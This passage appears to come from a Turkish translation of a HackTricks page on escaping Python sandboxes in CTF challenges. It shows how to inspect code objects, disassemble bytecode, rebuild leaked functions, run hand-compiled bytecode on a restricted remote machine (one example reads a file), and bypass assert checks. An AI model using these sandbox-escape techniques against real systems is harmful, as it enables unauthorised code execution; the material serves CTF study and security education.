b = 'text'
def f(x):
    return x
f(5)
'''
c=compile(s, "", "exec")

# __doc__: Get the description of the function, if any
print.__doc__

# co_consts: Constants
get_flag.__code__.co_consts
(None, 1, 'secretcode', 'some', 'array', 'THIS-IS-THE-FALG!', 'Nope')

c.co_consts #Remember that the exec mode in compile() generates a bytecode that finally returns None.
(5, 'text', <code object f at 0x7f9ca0133540, file "", line 4>, 'f', None

# co_names: Names used by the bytecode which can be global variables, functions, and classes or also attributes loaded from objects.
get_flag.__code__.co_names
()

c.co_names
('a', 'b', 'f')


#co_varnames: Local names used by the bytecode (arguments first, then the local variables)
get_flag.__code__.co_varnames
('some_input', 'var1', 'var2', 'var3')

#co_cellvars: Nonlocal variables These are the local variables of a function accessed by its inner functions.
get_flag.__code__.co_cellvars
()

#co_freevars: Free variables are the local variables of an outer function which are accessed by its inner function.
get_flag.__code__.co_freevars
()

#Get bytecode
get_flag.__code__.co_code
'd\x01\x00}\x01\x00d\x02\x00}\x02\x00d\x03\x00d\x04\x00g\x02\x00}\x03\x00|\x00\x00|\x02\x00k\x02\x00r(\x00d\x05\x00Sd\x06\x00Sd\x00\x00S'
```

### <span class="translation-source-anchor" id="disassembly-a-function"></span>**Bir işlevin makine koduna ayrıştırılması**

```python
import dis
dis.dis(get_flag)
  2           0 LOAD_CONST               1 (1)
              3 STORE_FAST               1 (var1)

  3           6 LOAD_CONST               2 ('secretcode')
              9 STORE_FAST               2 (var2)

  4          12 LOAD_CONST               3 ('some')
             15 LOAD_CONST               4 ('array')
             18 BUILD_LIST               2
             21 STORE_FAST               3 (var3)

  5          24 LOAD_FAST                0 (some_input)
             27 LOAD_FAST                2 (var2)
             30 COMPARE_OP               2 (==)
             33 POP_JUMP_IF_FALSE       40

  6          36 LOAD_CONST               5 ('THIS-IS-THE-FLAG!')
             39 RETURN_VALUE

  8     >>   40 LOAD_CONST               6 ('Nope')
             43 RETURN_VALUE
             44 LOAD_CONST               0 (None)
             47 RETURN_VALUE
```

Python korumalı alanında `dis` modülünü **içe aktaramıyorsanız** , işlevin **bayt kodunu** (`get_flag.func_code.co_code`) elde edip yerel ortamda **çözümleyebilirsiniz** . Yüklenen değişkenlerin içeriğini (`LOAD_CONST`) göremezsiniz; ancak `LOAD_CONST`, yüklenen değişkenin ofsetini de bildirdiğinden, bunları (`get_flag.func_code.co_consts`) üzerinden tahmin edebilirsiniz.

```python
dis.dis('d\x01\x00}\x01\x00d\x02\x00}\x02\x00d\x03\x00d\x04\x00g\x02\x00}\x03\x00|\x00\x00|\x02\x00k\x02\x00r(\x00d\x05\x00Sd\x06\x00Sd\x00\x00S')
          0 LOAD_CONST          1 (1)
          3 STORE_FAST          1 (1)
          6 LOAD_CONST          2 (2)
          9 STORE_FAST          2 (2)
         12 LOAD_CONST          3 (3)
         15 LOAD_CONST          4 (4)
         18 BUILD_LIST          2
         21 STORE_FAST          3 (3)
         24 LOAD_FAST           0 (0)
         27 LOAD_FAST           2 (2)
         30 COMPARE_OP          2 (==)
         33 POP_JUMP_IF_FALSE    40
         36 LOAD_CONST          5 (5)
         39 RETURN_VALUE
    >>   40 LOAD_CONST          6 (6)
         43 RETURN_VALUE
         44 LOAD_CONST          0 (0)
         47 RETURN_VALUE
```

## <span class="translation-source-anchor" id="compiling-python"></span>Python Derleme

Şimdi, çalıştıramadığınız bir işlev hakkındaki bilgileri bir şekilde **dökümleyebildiğinizi** , ancak sızdırılan işlevi **çalıştırmanız** **gerektiğini** varsayalım.\
Aşağıdaki örnekte olduğu gibi, söz konusu işlevin **kod nesnesine erişebilirsiniz** ; ancak yalnızca ayrıştırma çıktısını okuyarak bayrağın nasıl hesaplanacağını **bilemezsiniz** (_daha karmaşık bir `calc_flag` işlevi olduğunu düşünün_).<sup>[[3]](#references)</sup>

```python
def get_flag(some_input):
    var1=1
    var2="secretcode"
    var3=["some","array"]
    def calc_flag(flag_rot2):
        return ''.join(chr(ord(c)-2) for c in flag_rot2)
    if some_input == var2:
        return calc_flag("VjkuKuVjgHnci")
    else:
        return "Nope"
```

### <span class="translation-source-anchor" id="creating-the-code-object"></span>Kod nesnesini oluşturma

Öncelikle, sızdırılan işlevimizi çalıştırmak üzere bir kod nesnesi oluşturabilmek için **kod nesnesinin nasıl oluşturulup çalıştırılacağını** bilmemiz gerekir:

```python
code_type = type((lambda: None).__code__)
# Check the following hint if you get an error in calling this
code_obj = code_type(co_argcount, co_kwonlyargcount,
               co_nlocals, co_stacksize, co_flags,
               co_code, co_consts, co_names,
               co_varnames, co_filename, co_name,
               co_firstlineno, co_lnotab, freevars=None,
               cellvars=None)

# Execution
eval(code_obj) #Execute as a whole script

# If you have the code of a function, execute it
mydict = {}
mydict['__builtins__'] = __builtins__
function_type(code_obj, mydict, None, None, None)("secretcode")
```

> [!TIP]
> Python sürümüne bağlı olarak `code_type` **parametrelerinin** **sırası değişebilir**. Kullandığınız Python sürümündeki parametre sırasını öğrenmenin en iyi yolu şunu çalıştırmaktır:
>
> ```
> import types
> types.CodeType.__doc__
> 'code(argcount, posonlyargcount, kwonlyargcount, nlocals, stacksize,\n      flags, codestring, constants, names, varnames, filename, name,\n      firstlineno, lnotab[, freevars[, cellvars]])\n\nCreate a code object.  Not for the faint of heart.'
> ```

### <span class="translation-source-anchor" id="recreating-a-leaked-function"></span>Sızdırılmış bir işlevi yeniden oluşturma

> [!WARNING]
> Aşağıdaki örnekte, işlevi yeniden oluşturmak için gereken tüm verileri doğrudan işlevin kod nesnesinden alacağız. Gerçek bir **örnekte**, işlevi çalıştırmak için gereken tüm **değerler** **`code_type`** , **sızdırmanız gereken şeydir**.

```python
fc = get_flag.__code__
# In a real situation the values like fc.co_argcount are the ones you need to leak
code_obj = code_type(fc.co_argcount, fc.co_kwonlyargcount, fc.co_nlocals, fc.co_stacksize, fc.co_flags, fc.co_code, fc.co_consts, fc.co_names, fc.co_varnames, fc.co_filename, fc.co_name, fc.co_firstlineno, fc.co_lnotab, cellvars=fc.co_cellvars, freevars=fc.co_freevars)

mydict = {}
mydict['__builtins__'] = __builtins__
function_type(code_obj, mydict, None, None, None)("secretcode")
#ThisIsTheFlag
```

### <span class="translation-source-anchor" id="bypass-defenses"></span>Savunmaları Aşma

Bu yazının başındaki önceki örneklerde, **`compile` işlevini kullanarak herhangi bir Python kodunun nasıl çalıştırılacağını görebilirsiniz**. Bu ilginç çünkü döngüler ve diğer her şeyle birlikte tüm **betikleri** tek bir **satırda** çalıştırabilirsiniz (aynısını **`exec`** kullanarak da yapabiliriz).\
Her neyse, bazen yerel bir makinede **derlenmiş bir nesne** **oluşturup** bunu **CTF makinesinde** çalıştırmak kullanışlı olabilir (örneğin CTF'de `compiled` işlevi olmadığı için).

Örneğin, _./poc.py_ dosyasını okuyan bir işlevi elle derleyip çalıştıralım:

```python
#Locally
def read():
    return open("./poc.py",'r').read()

read.__code__.co_code
't\x00\x00d\x01\x00d\x02\x00\x83\x02\x00j\x01\x00\x83\x00\x00S'
```

```python
#On Remote
function_type = type(lambda: None)
code_type = type((lambda: None).__code__) #Get <type 'type'>
consts = (None, "./poc.py", 'r')
bytecode = 't\x00\x00d\x01\x00d\x02\x00\x83\x02\x00j\x01\x00\x83\x00\x00S'
names = ('open','read')

# And execute it using eval/exec
eval(code_type(0, 0, 3, 64, bytecode, consts, names, (), 'noname', '<module>', 1, '', (), ()))

#You could also execute it directly
mydict = {}
mydict['__builtins__'] = __builtins__
codeobj = code_type(0, 0, 3, 64, bytecode, consts, names, (), 'noname', '<module>', 1, '', (), ())
function_type(codeobj, mydict, None, None, None)()
```

`eval` veya `exec` erişiminiz yoksa **uygun bir işlev** oluşturabilirsiniz; ancak bu işlevi doğrudan çağırmak genellikle şu hatayla sonuçlanır: _kısıtlı modda oluşturucuya erişilemiyor_. Bu nedenle, **bu işlevi çağırmak için kısıtlı ortamda olmayan bir işleve ihtiyacınız var.**

```python
#Compile a regular print
ftype = type(lambda: None)
ctype = type((lambda: None).func_code)
f = ftype(ctype(1, 1, 1, 67, '|\x00\x00GHd\x00\x00S', (None,), (), ('s',), 'stdin', 'f', 1, ''), {})
f(42)
```

## <span class="translation-source-anchor" id="decompiling-compiled-python"></span>Derlenmiş Python Kodunun Tersine Derlenmesi

[**https://www.decompiler.com/**](https://www.decompiler.com) gibi araçlarla, verilen derlenmiş Python kodu **tersine derlenebilir**.

**Şu eğitime göz atın**:


{{#ref}}
../../basic-forensic-methodology/specific-software-file-type-tricks/.pyc.md
{{#endref}}

## <span class="translation-source-anchor" id="misc-python"></span>Çeşitli Python Konuları

### <span class="translation-source-anchor" id="assert"></span>Doğrula

`-O` parametresiyle optimizasyonlar etkinleştirilerek çalıştırılan Python, assert ifadelerini ve **debug** değerine bağlı tüm kodları kaldırır.\
Bu nedenle, aşağıdaki gibi kontroller:<sup>[[6]](#references)</sup>

```python
def check_permission(super_user):
    try:
        assert(super_user)
        print("\nYou are a super user\n")
    except AssertionError:
        print(f"\nNot a Super User!!!\n")
```

atlanır

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Pyjail](https://lbarman.ch/blog/pyjail/)
- [2] [Python Korumalı Alanından Kaçış - CTF Wiki](https://ctf-wiki.github.io/ctf-wiki/pwn/linux/sandbox/python-sandbox-escape/)
- [3] [Python korumalı alanından kaçış (NdH 2013 yeterlilik sınavı çözüm yazısı)](https://blog.delroth.net/2013/03/escaping-a-python-sandbox-ndh-2013-quals-writeup/)
- [4] [Python 'sandbox' kaçışı](https://gynvael.coldwind.pl/n/python_sandbox_escape)
- [5] [Eval gerçekten tehlikelidir](https://nedbatchelder.com/blog/201206/eval_really_is_dangerous.html)
- [6] [Assert İfadeleri Nasıl Hack'lenmenize Yol Açabilir](https://infosecwriteups.com/how-assertions-can-get-you-hacked-da22c84fb8f6)
- [7] [CVE-2023-33733 (ReportLab rl_safe_eval ifade değerlendirme RCE'si) – NVD](https://nvd.nist.gov/vuln/detail/cve-2023-33733)
- [8] [c53elyas/CVE-2023-33733 PoC ve inceleme yazısı](https://github.com/c53elyas/CVE-2023-33733)
- [9] [0xdf: University (HTB) – RCE elde etmek için xhtml2pdf/ReportLab CVE-2023-33733'ten yararlanma](https://0xdf.gitlab.io/2025/08/09/htb-university.html)
- [10] [0xdf: HTB Interpreter – Mirth Connect XStream RCE'si, Mirth karma değerlerinin kırılması ve Flask f-string eval ayrıcalık yükseltmesi](https://0xdf.gitlab.io/2026/05/30/htb-interpreter.html)
- [11] [SECCON CTF 2022 Elemeleri: Yazar çözümleri (İngilizce)](https://blog.arkark.dev/2022/11/18/seccon-en/#misc-latexipy)
- [12] [Bir LLM RCE'sinin Anatomisi - CyberArk Tehdit Araştırma Blogu](https://www.cyberark.com/resources/threat-research-blog/anatomy-of-an-llm-rce)
- [13] [BuckeyeCTF 2024 Yazar Çözümleri](https://corgi.rip/posts/buckeye-writeups/)
- [14] [GeeksforGeeks – Python'da str.format() Güvenlik Açığı](https://www.geeksforgeeks.org/vulnerability-in-str-format-in-python/)
- [15] [ur4ndom – GCTF 2022 Ağaç Kutusu](https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/)
- [16] [checkoway.net - Düşünceler - Pickle](https://checkoway.net/musings/pickle)
- [17] [AWS MCP Python Korumalı Alanını Aşmak](https://xplo1t-sec.github.io/posts/breaking-the-aws-mcp-python-sandbox/)
- [18] [PEP 634 - Yapısal Desen Eşleştirme: Belirtim](https://peps.python.org/pep-0634/#class-patterns)
- [19] [Python belgeleri - Yerleşik İşlevler: `eval()` ve `str()`](https://docs.python.org/3/library/functions.html)

{{#include ../../../banners/hacktricks-training.md}}
